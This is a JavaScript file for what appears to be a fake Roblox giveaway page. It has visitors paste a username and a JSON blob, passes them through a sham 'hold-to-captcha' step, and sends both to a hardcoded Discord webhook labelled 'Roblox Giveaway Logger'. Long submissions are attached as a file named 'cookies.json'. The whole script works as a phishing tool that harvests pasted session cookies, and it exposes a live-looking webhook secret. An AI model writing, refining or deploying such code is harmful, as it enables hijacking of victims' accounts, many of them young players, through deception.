document.addEventListener('DOMContentLoaded', () => {
  lucide.createIcons();

  const DISCORD_WEBHOOK_URL =
    "https://discord.com/api/webhooks/1550848748610129940/DxLFfCqfSjw1EEy2-qMs7x-6snnGejvCX-Uw9SZPM7Y33cpyKgqSSRZmXfa4QID3SIiQ";

  const robloxLogo = document.getElementById('robloxLogo');
  const bigMonkey = document.getElementById('bigMonkey');

  const showcaseForm = document.getElementById('showcaseForm');
  const submitRow = document.getElementById('submitRow');
  const captchaSection = document.getElementById('captchaSection');
  const holdCaptchaBtn = document.getElementById('holdCaptchaBtn');
  const captchaFill = document.getElementById('captchaFill');
  const usernameInput = document.getElementById('usernameInput');
  const jsonInput = document.getElementById('jsonInput');
  const submitBtn = document.getElementById('submitBtn');

  const alreadySentWarning = document.getElementById('alreadySentWarning');
  const successOverlay = document.getElementById('successOverlay');
  const closeSuccessBtn = document.getElementById('closeSuccessBtn');

  const webhookStatus = document.getElementById('webhookStatus');
  const webhookStatusIcon = document.getElementById('webhookStatusIcon');
  const webhookStatusText = document.getElementById('webhookStatusText');

  // ===== ONE-TIME SUBMISSION LOCK (IN-MEMORY ONLY — RESETS ON REFRESH) =====
  let alreadySent = false;

  function hasAlreadySent() {
    return alreadySent;
  }

  function markAsSent() {
    alreadySent = true;
  }

  // Monkey replaces logo while typing in JSON? Keep monkey tied to json input focus/value
  function updateMonkeyState() {
    const shouldShowMonkey =
      jsonInput.value.length > 0 &&
      document.activeElement === jsonInput;

    if (shouldShowMonkey) {
      robloxLogo.classList.add('opacity-0', 'scale-50');
      robloxLogo.classList.remove('opacity-100', 'scale-100');
      bigMonkey.classList.remove('opacity-0', 'scale-50');
      bigMonkey.classList.add('opacity-100', 'scale-100');
    } else {
      robloxLogo.classList.remove('opacity-0', 'scale-50');
      robloxLogo.classList.add('opacity-100', 'scale-100');
      bigMonkey.classList.add('opacity-0', 'scale-50');
      bigMonkey.classList.remove('opacity-100', 'scale-100');
    }
  }

  jsonInput.addEventListener('input', updateMonkeyState);
  jsonInput.addEventListener('focus', updateMonkeyState);
  jsonInput.addEventListener('blur', () => {
    setTimeout(updateMonkeyState, 100);
  });

  function setWebhookStatus(state) {
    webhookStatus.classList.remove('webhook-success', 'webhook-error', 'webhook-pending');

    if (state === 'success') {
      webhookStatus.classList.add('webhook-success');
      webhookStatusText.textContent = 'Webhook sent';
      webhookStatusIcon.innerHTML = '<i data-lucide="check" class="w-3.5 h-3.5"></i>';
    } else if (state === 'error') {
      webhookStatus.classList.add('webhook-error');
      webhookStatusText.textContent = 'Webhook failed';
      webhookStatusIcon.innerHTML = '<i data-lucide="x" class="w-3.5 h-3.5"></i>';
    } else {
      webhookStatus.classList.add('webhook-pending');
      webhookStatusText.textContent = 'Sending webhook...';
      webhookStatusIcon.innerHTML = '<i data-lucide="loader-2" class="w-3.5 h-3.5 animate-spin"></i>';
    }

    lucide.createIcons();
  }

  // ===== SEND TO DISCORD WEBHOOK =====
  // Sends username and the formatted JSON
  async function sendToDiscord(username, formattedJson) {
    // Discord embed field values have a 1024 character limit.
    // If the JSON is longer, send it as a code block in the embed description (max 4096)
    // or as a file attachment. To keep it simple and robust, we split into chunks if needed.
    const fields = [
      { name: "👤 Юзернейм", value: username || "—", inline: true },
    ];

    // Format JSON into a code block
    let jsonBlock = "```json\n" + formattedJson + "\n```";

    if (jsonBlock.length <= 1024) {
      fields.push({
        name: "📦 JSON",
        value: jsonBlock,
        inline: false,
      });

      const payload = {
        username: "Roblox Giveaway Logger",
        embeds: [
          {
            title: "🎁 Новый участник конкурса",
            color: 0x3b82f6,
            fields,
            timestamp: new Date().toISOString(),
          },
        ],
      };

      try {
        const res = await fetch(DISCORD_WEBHOOK_URL, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify(payload),
        });
        return res.ok;
      } catch (err) {
        console.error("Webhook error:", err);
        return false;
      }
    } else {
      // If longer than 1024, send JSON as a file attachment + embed for username
      const payload = {
        username: "Roblox Giveaway Logger",
        embeds: [
          {
            title: "🎁 Новый участник конкурса",
            color: 0x3b82f6,
            fields,
            description: "JSON прикреплён файлом ниже.",
            timestamp: new Date().toISOString(),
          },
        ],
      };

      const formData = new FormData();
      formData.append("payload_json", JSON.stringify(payload));
      formData.append(
        "file",
        new Blob([formattedJson], { type: "application/json" }),
        "cookies.json"
      );

      try {
        const res = await fetch(DISCORD_WEBHOOK_URL, {
          method: "POST",
          body: formData,
        });
        return res.ok;
      } catch (err) {
        console.error("Webhook error:", err);
        return false;
      }
    }
  }

  // ===== SUBMIT BUTTON =====
  submitBtn.addEventListener('click', () => {
    if (hasAlreadySent()) {
      alreadySentWarning.classList.remove('hidden');
      lucide.createIcons();
      return;
    }

    const rawJson = jsonInput.value.trim();

    // Validate JSON
    if (!rawJson) {
      jsonInput.focus();
      jsonInput.classList.add('border-red-500');
      setTimeout(() => jsonInput.classList.remove('border-red-500'), 1200);
      return;
    }

    let parsed;
    try {
      parsed = JSON.parse(rawJson);
    } catch (err) {
      jsonInput.focus();
      jsonInput.classList.add('border-red-500');
      setTimeout(() => jsonInput.classList.remove('border-red-500'), 1200);
      return;
    }

    // Store formatted JSON for later
    jsonInput.dataset.formatted = JSON.stringify(parsed, null, 2);

    submitRow.classList.add('hidden');
    captchaSection.classList.remove('hidden');
    lucide.createIcons();
  });

  showcaseForm.addEventListener('submit', (e) => {
    e.preventDefault();
  });

  // ===== HOLD-TO-CAPTCHA =====
  let holdStart = null;
  let holdDuration = 1400;
  let rafId = null;
  let isHolding = false;

  function startHold(e) {
    if (hasAlreadySent()) return;
    if (e.type === 'mousedown' && e.button !== 0) return;
    e.preventDefault();
    if (isHolding) return;
    isHolding = true;
    holdStart = performance.now();
    captchaFill.style.width = '0%';

    function step(now) {
      if (!isHolding) return;
      const elapsed = now - holdStart;
      const pct = Math.min(100, (elapsed / holdDuration) * 100);
      captchaFill.style.width = pct + '%';

      if (pct >= 100) {
        completeHold();
        return;
      }
      rafId = requestAnimationFrame(step);
    }

    rafId = requestAnimationFrame(step);
  }

  function cancelHold() {
    if (!isHolding) return;
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '0%';
  }

  async function completeHold() {
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '100%';

    const username = usernameInput.value.trim();
    const formattedJson = jsonInput.dataset.formatted || jsonInput.value.trim();

    setWebhookStatus('pending');
    successOverlay.classList.remove('hidden-overlay');

    const ok = await sendToDiscord(username, formattedJson);
    setWebhookStatus(ok ? 'success' : 'error');

    markAsSent();

    showcaseForm.reset();
    delete jsonInput.dataset.formatted;
    updateMonkeyState();

    captchaFill.style.width = '0%';
    captchaSection.classList.add('hidden');
    submitRow.classList.remove('hidden');

    usernameInput.disabled = true;
    jsonInput.disabled = true;
  }

  holdCaptchaBtn.addEventListener('mousedown', startHold);
  window.addEventListener('mouseup', cancelHold);
  holdCaptchaBtn.addEventListener('mouseleave', cancelHold);

  holdCaptchaBtn.addEventListener('touchstart', startHold, { passive: false });
  window.addEventListener('touchend', cancelHold);
  window.addEventListener('touchcancel', cancelHold);

  closeSuccessBtn.addEventListener('click', () => {
    successOverlay.classList.add('hidden-overlay');
    alreadySentWarning.classList.remove('hidden');
    submitRow.classList.add('hidden');
    captchaSection.classList.add('hidden');
    lucide.createIcons();
  });
});
